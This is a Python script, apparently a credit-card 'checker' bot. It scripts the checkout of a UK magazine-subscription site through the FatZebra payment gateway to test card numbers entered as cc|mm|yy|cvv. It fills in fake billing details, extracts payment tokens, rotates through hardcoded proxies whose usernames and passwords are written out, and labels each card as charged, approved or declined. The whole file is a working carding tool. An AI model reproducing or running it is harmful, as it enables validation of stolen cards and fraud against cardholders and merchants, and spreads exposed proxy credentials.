"""
fatzebra.py — FatZebra checker via iSubscribe UK (proxy-rotated, retry)
"""
import requests
import re
import time
import random
import logging
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
logger = logging.getLogger("fatzebra")

TARGET_URL = "https://www.isubscribe.co.uk/She-Kicks-Magazine-Subscription.cfm"
MAX_ATTEMPTS = 4

PROXY_LIST = [
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@cz-pra.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@nz-auc.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@co-bog.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@il-tel.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@hu-bud.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@ro-buk.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@ie-dub.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@fi-esp.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@jp-tok.pvdata.host:8080",
    "http://g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2@se-sto.pvdata.host:8080",
    "http://OR1673915314:LMf4JcDV@208.196.99.128:8813",
    "http://naveed:Qwerty_123ABC@196.244.48.124:12345",
]

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
      "AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/131.0.0.0 Safari/537.36")


def capture(text, start_str, end_str):
    try:
        i = text.find(start_str)
        if i == -1:
            return ""
        i += len(start_str)
        j = text.find(end_str, i)
        if j == -1:
            return ""
        return text[i:j].strip()
    except Exception:
        return ""


def _new_session(proxy: str = None):
    s = requests.Session()
    s.verify = False
    s.headers.update({
        "user-agent": UA,
        "accept-language": "en-GB,en;q=0.9",
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def _is_retryable(msg: str) -> bool:
    ml = (msg or "").lower()
    return any(k in ml for k in (
        "connection", "timeout", "timed out", "proxy", "ssl",
        "max retries", "token extraction", "nonce", "csrf",
        "could not resolve", "tunnel",
    ))


def process_fatzebra_card(card_line: str) -> dict:
    start_time = time.time()
    cc_formatted = "UNKNOWN"

    parts = card_line.strip().split("|")
    if len(parts) != 4:
        return {"card": card_line, "status": "ERROR",
                "message": "invalid format", "time": 0.0, "success": False}

    cc, month, year, cvv = parts
    if len(month) == 1:
        month = f"0{month}"
    if len(year) == 2:
        year = f"20{year}"
    cc_formatted = f"{cc}|{month}|{year}|{cvv}"

    last_err = "unknown"
    used_proxies = set()

    for attempt in range(MAX_ATTEMPTS):
        available = [p for p in PROXY_LIST if p not in used_proxies] or PROXY_LIST
        proxy = random.choice(available)
        used_proxies.add(proxy)

        try:
            result = _try_check(cc, month, year, cvv, proxy, start_time)
            if result is None:
                last_err = "internal error"
                continue
            if _is_retryable(result.get("message", "")):
                last_err = result["message"]
                time.sleep(0.5)
                continue
            return result
        except Exception as e:
            last_err = f"{type(e).__name__}: {str(e)[:100]}"
            logger.warning(f"[fatzebra] attempt {attempt+1} exc: {last_err}")
            time.sleep(0.5)
            continue

    return {
        "card": cc_formatted,
        "status": "ERROR",
        "message": f"max retries: {last_err[:120]}",
        "time": time.time() - start_time,
        "success": False,
    }


def _try_check(cc, month, year, cvv, proxy, start_time) -> dict:
    session = _new_session(proxy)

    r = session.get(TARGET_URL, timeout=25)
    if r.status_code != 200:
        return {"card": f"{cc}|{month}|{year}|{cvv}", "status": "ERROR",
                "message": f"page HTTP {r.status_code}",
                "time": time.time() - start_time, "success": False}

    r_ = r.text
    pi = capture(r_, "prodId=", "&amp")
    ps = capture(r_, "prodSubId=", "&amp")
    if not pi or not ps:
        return {"card": f"{cc}|{month}|{year}|{cvv}", "status": "ERROR",
                "message": "product id extraction failed",
                "time": time.time() - start_time, "success": False}

    session.get(
        f"https://www.isubscribe.co.uk/cart.cfm?action=add&prodId={pi}&prodSubId={ps}&qty=1",
        timeout=20,
    )

    email = "test@gmail.com"
    data3 = (
        "itemcount=1&guestcheckout=true&userid=&email=" + email +
        "&title=Mr.&firstname=John&lastname=Doe&phone=1234567890&company="
        "&street=1+Warwick+Road&suburb=Thames+Ditton&postcode=KT7+0PR"
        "&state=&otherstate=&country=United+Kingdom"
        f"&prodsubid_1={ps}&prodtitle_1=She+Kicks+Magazine"
        "&emaildelivery_1=0&isdigital_1=0&isgiftvoucher_1=0&xmas_start_1=0&renewal_1=0"
        "&gift_1=0&senderfirstname_1=+&email_1=&message_1="
        "&senddate_1=18%2F10%2F2023"
        "&address_1=billing&title_1=Mr.&firstname_1=John&lastname_1=Doe"
        "&company_1=&street_1=1+Warwick+Road&suburb_1=Thames+Ditton"
        "&postcode_1=KT7+0PR&state_1=United+Kingfonm&country_1=United+Kingdom"
        "&publisher_post=0&organisations_post=0&isubscribe_terms=1"
    )
    session.post(
        "https://www.isubscribe.co.uk/ssl/checkout/index.cfm?view=new&mode=admin&action=setbilling&formmode=new&ajax=true",
        headers={"content-type": "application/x-www-form-urlencoded"},
        data=data3, timeout=20,
    )

    if cc.startswith("3"):
        typec = "AMEX"
    elif cc.startswith("4"):
        typec = "VISA"
    elif cc.startswith("5"):
        typec = "Mastercard"
    else:
        typec = "VISA"

    session.post(
        "https://www.isubscribe.co.uk/ssl/checkout/index.cfm?view=new&mode=admin&action=setpayment&formmode=new&ajax=true",
        headers={"content-type": "application/x-www-form-urlencoded"},
        data=f"paymentMethod=creditcard&walletToken=&card={typec}",
        timeout=20,
    )

    r5 = session.get(
        "https://www.isubscribe.co.uk/ssl/checkout/index.cfm?view=new&step=confirm",
        timeout=25,
    )
    r5_ = r5.text
    ft  = capture(r5_, "fzToken = '", "'")
    ve  = capture(r5_, '"verification" value="', '"')
    am  = capture(r5_, "amount: ", ",")

    if not ft:
        return {"card": f"{cc}|{month}|{year}|{cvv}", "status": "ERROR",
                "message": "token extraction failed",
                "time": time.time() - start_time, "success": False}

    r6 = session.get("https://paynow.pmnts.io/sdk/bridge", timeout=20)
    cs = capture(r6.text, "'X-CSRF-Token': \"", '"')

    headers7 = {
        "x-csrf-token": cs,
        "authorization": f"Bearer {ft}",
        "content-type": "application/json",
    }
    session.post(
        "https://paynow.pmnts.io/sdk/credit_cards",
        headers=headers7,
        json={
            "card_holder": "John Doe",
            "card_number": cc,
            "card_expiry": f"{month}/{year[-2:]}",
            "cvv": cvv,
        },
        timeout=20,
    )

    data13 = (
        "return_path=https%3A%2F%2Fwww.isubscribe.co.uk%2Fssl%2Fcheckout%2Findex.cfm%3Fview%3Dnew%26step%3Dconfirm%26mode%3Dadmin%26action%3DplaceOrder%26source%3Dconfirm"
        f"&verification={ve}&card_type={typec}&card_number={cc}"
        f"&card_holder=John+Doe&expiry_month={month}&expiry_year={year[-2:]}&cvv={cvv}"
    )
    session.post(
        "https://gateway.pmnts.io/v2/credit_cards/direct/isubscribeunitedkingdom",
        headers={"content-type": "application/x-www-form-urlencoded"},
        data=data13, timeout=25,
    )

    r14 = session.get(
        "https://www.isubscribe.co.uk/ssl/checkout/index.cfm?view=returning&step=confirm&formmode=edit&source=confirm&error=true&errorno=05",
        timeout=25,
    )

    msg1 = capture(r14.text, '<div class="alert alert-danger alert-dismissable" id="', '">')
    msg2 = ""
    if msg1:
        msg2 = capture(r14.text,
                       f'<div class="alert alert-danger alert-dismissable" id="{msg1}">',
                       "<br>")
    message = re.sub(r"<[^>]+>", "", msg2 or "").strip()
    message = " ".join(message.split())

    elapsed = time.time() - start_time

    if r14.status_code == 302:
        return {"card": f"{cc}|{month}|{year}|{cvv}", "status": "CHARGED",
                "message": "PAYMENT_COMPLETED", "time": elapsed, "success": True}
    if "insufficient funds" in message.lower():
        return {"card": f"{cc}|{month}|{year}|{cvv}", "status": "APPROVED",
                "message": "Insufficient Funds", "time": elapsed, "success": True}
    return {"card": f"{cc}|{month}|{year}|{cvv}", "status": "DECLINED",
            "message": message or "Transaction declined",
            "time": elapsed, "success": False}


# ── BOT INTEGRATION ────────────────────────────────────────────────────
def check_one(card_line):
    """
    Normalized wrapper for bot integration.
    Returns {outcome, message, card, raw_response, time}.
    """
    res = process_fatzebra_card(card_line)
    status = (res.get("status") or "").upper()
    outcome = {
        "CHARGED":   "charged",
        "APPROVED":  "approved",
        "DECLINED":  "declined",
        "ERROR":     "error",
    }.get(status, "error")
    return {
        "outcome": outcome,
        "message": res.get("message") or status or "Unknown",
        "card": res.get("card") or card_line,
        "time": res.get("time", 0.0),
        "raw_response": {
            "status": status,
            "message": res.get("message"),
            "success": res.get("success"),
            "time": res.get("time"),
        },
    }


def main():
    import sys
    logging.basicConfig(level=logging.INFO,
                        format="%(asctime)s [%(levelname)s] %(message)s")
    if len(sys.argv) > 1:
        card = sys.argv[1]
        print(f"checking {card} ...")
        res = process_fatzebra_card(card)
        print(f"  status  : {res['status']}")
        print(f"  message : {res['message']}")
        print(f"  time    : {res['time']:.2f}s")
        return
    while True:
        try:
            card = input("Card (cc|mm|yy|cvv) or 'exit': ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if card.lower() in ("exit", "quit", "q"):
            break
        if not card:
            continue
        res = process_fatzebra_card(card)
        print(f"  status  : {res['status']}")
        print(f"  message : {res['message']}")
        print(f"  time    : {res['time']:.2f}s")


if __name__ == "__main__":
    main()